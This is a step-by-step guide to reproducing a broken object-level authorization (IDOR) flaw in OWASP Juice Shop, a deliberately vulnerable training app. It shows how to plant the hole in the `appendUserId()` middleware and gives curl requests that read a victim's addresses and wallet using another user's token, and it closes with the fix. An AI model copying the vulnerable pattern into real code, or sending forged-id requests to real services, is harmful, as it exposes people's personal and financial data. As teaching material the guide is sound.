# CWE-639 — Reproduction Steps (OWASP Juice Shop)

**Vulnerability:** IDOR / Authorization Bypass Through User-Controlled Key (Broken Object-Level Authorization)
**Related CWE:** CWE-284 (Improper Access Control) · **OWASP A01:2021 — Broken Access Control**
**Location:** `lib/insecurity.ts` → function `appendUserId()`
**Root cause:** the shared middleware trusts a client-supplied `req.body.UserId` instead of always deriving identity
from the token, so an attacker who sends another user's id is treated as that user by every route scoped to
`where { UserId: req.body.UserId }`.

---

## Part 1 — Introduce the vulnerability

### Step 1 — Open the file
```bash
cd /path/to/juice-shop
nano lib/insecurity.ts
```

### Step 2 — Find appendUserId() and change the identity line

**Before (safe) — identity always from the token:**
```ts
export const appendUserId = () => {
  return (req: Request, res: Response, next: NextFunction) => {
    try {
      req.body.UserId = authenticatedUsers.tokenMap[utils.jwtFrom(req)].data.id
      next()
    } catch (error: unknown) {
      res.status(401).json({ status: 'error', message: utils.getErrorMessage(error) })
    }
  }
}
```

**After (vulnerable) — client UserId shadows the token:**
```ts
export const appendUserId = () => {
  return (req: Request, res: Response, next: NextFunction) => {
    try {
      req.body.UserId = req.body.UserId ?? authenticatedUsers.tokenMap[utils.jwtFrom(req)].data.id
      next()
    } catch (error: unknown) {
      res.status(401).json({ status: 'error', message: utils.getErrorMessage(error) })
    }
  }
}
```

### Step 3 — Confirm the change is in the source
```bash
grep -n "req.body.UserId ??" lib/insecurity.ts
```
Expected: one match showing `req.body.UserId = req.body.UserId ?? ...` ✅

### Step 4 — Build
```bash
npm run build
```

### Step 5 — Start (leave running)
```bash
npm start
```
Wait for `Server listening on port 3000`.
> If port busy: `lsof -ti:3000 | xargs kill -9` then `npm start`.

---

## Part 2 — Set up two users (attacker + victim)

### Step 6 — Create the VICTIM and add an address to their account
```bash
# register victim
curl -s -X POST http://localhost:3000/api/Users -H "Content-Type: application/json" \
  -d '{"email":"victim@test.com","password":"Victim123","passwordRepeat":"Victim123","securityQuestion":{"id":1},"securityAnswer":"x"}'
# login victim -> copy the token
curl -s -X POST http://localhost:3000/rest/user/login -H "Content-Type: application/json" \
  -d '{"email":"victim@test.com","password":"Victim123"}'
```
Note the victim's **user id** (from the register response, e.g. `"id":26`). Add an address as the victim (use the victim token):
```bash
curl -s -X POST http://localhost:3000/api/Addresss -H "Content-Type: application/json" -b "token=<VICTIM_TOKEN>" \
  -d '{"fullName":"Victim","mobileNum":9999999999,"zipCode":"12345","streetAddress":"1 Secret St","city":"Townsville","country":"X"}'
```

### Step 7 — Create the ATTACKER (a different account)
```bash
curl -s -X POST http://localhost:3000/api/Users -H "Content-Type: application/json" \
  -d '{"email":"attacker@test.com","password":"Attack123","passwordRepeat":"Attack123","securityQuestion":{"id":1},"securityAnswer":"x"}'
curl -s -X POST http://localhost:3000/rest/user/login -H "Content-Type: application/json" \
  -d '{"email":"attacker@test.com","password":"Attack123"}'
```
Copy the **attacker token**.

---

## Part 3 — Exploit: read the VICTIM's data with the ATTACKER's token

### Step 8 — Read the victim's addresses (send the victim's UserId in the body)
```bash
curl -s "http://localhost:3000/api/Addresss" -b "token=<ATTACKER_TOKEN>" \
  -H "Content-Type: application/json" -d '{"UserId":<VICTIM_ID>}' -G
```
Or via a POST-style body on endpoints that read it. The key is: the attacker's own token authenticates the request,
but `req.body.UserId=<VICTIM_ID>` makes the server return the **victim's** addresses.

### Step 9 — Read / credit the victim's wallet
```bash
# read victim wallet balance
curl -s "http://localhost:3000/rest/wallet/balance" -b "token=<ATTACKER_TOKEN>" \
  -H "Content-Type: application/json" -d '{"UserId":<VICTIM_ID>}'
```

### Step 10 — Read the result
- **Vulnerable:** the response contains the **victim's** addresses / wallet / cards — even though you authenticated as the attacker. ✅ CWE-639 confirmed.
- **Fixed:** the server ignores the body UserId, derives it from the attacker's token, and returns only the attacker's own (empty) data.

> Browser alternative: log in as the attacker, open DevTools Console, and `fetch('/api/Addresss', {method:'GET', headers:{'Content-Type':'application/json','Authorization':'Bearer '+localStorage.getItem('token')}, body:JSON.stringify({UserId:<VICTIM_ID>})})` — note some GETs ignore a body, so the backend/API test above is the reliable proof.

---

## What functions are affected (blast radius)

`appendUserId()` is middleware on these routes; each then queries `where { UserId: req.body.UserId }`:

| Route handler (file) | Exposed with a forged UserId |
|---|---|
| payment.ts (Cards) | victim's saved cards (read + delete) |
| address.ts (Addresss) | victim's addresses (read + delete) |
| wallet.ts | victim's wallet (read + credit) |
| order.ts (checkout) | charge / credit victim's wallet |
| memory.ts / dataExport.ts | victim's memories + data export |
| deluxe.ts (upgradeToDeluxe) | pay for deluxe from victim's wallet |
| basket.ts / basketItems.ts | operate on a basket scoped to the forged UserId |

---

## Why this is the true blast radius

Fixing ONE route (e.g. re-deriving the id inside `payment.ts`) leaves the other 5+ routes **still exploitable**, because
they all trust the value the **shared** `appendUserId` middleware wrote. The only complete fix is in `appendUserId()` itself.

---

## Impact on the application

- **Horizontal account-data takeover** — act on any user's objects by sending their UserId (no admin needed).
- **PII exposure** — read any user's cards, addresses, memories; export another user's full data archive.
- **Financial loss** — read, credit, or drain any user's wallet; buy deluxe from a victim's balance.
- **Data integrity loss** — delete other users' cards and addresses.
- **Scale** — one shared middleware exposes the whole account-data surface at once.

**Scope limit:** legitimate clients never send UserId (normal use unaffected); object-level (horizontal) only — not admin/role escalation.

---

## Reset / Fix

**Fixed code (secure) — remove the client shadow:**
```ts
req.body.UserId = authenticatedUsers.tokenMap[utils.jwtFrom(req)].data.id
```
Then `npm run build`. Legitimate flows never relied on a client UserId, so checkout, wallet, cards, addresses, and
data-export keep working for the real owner.
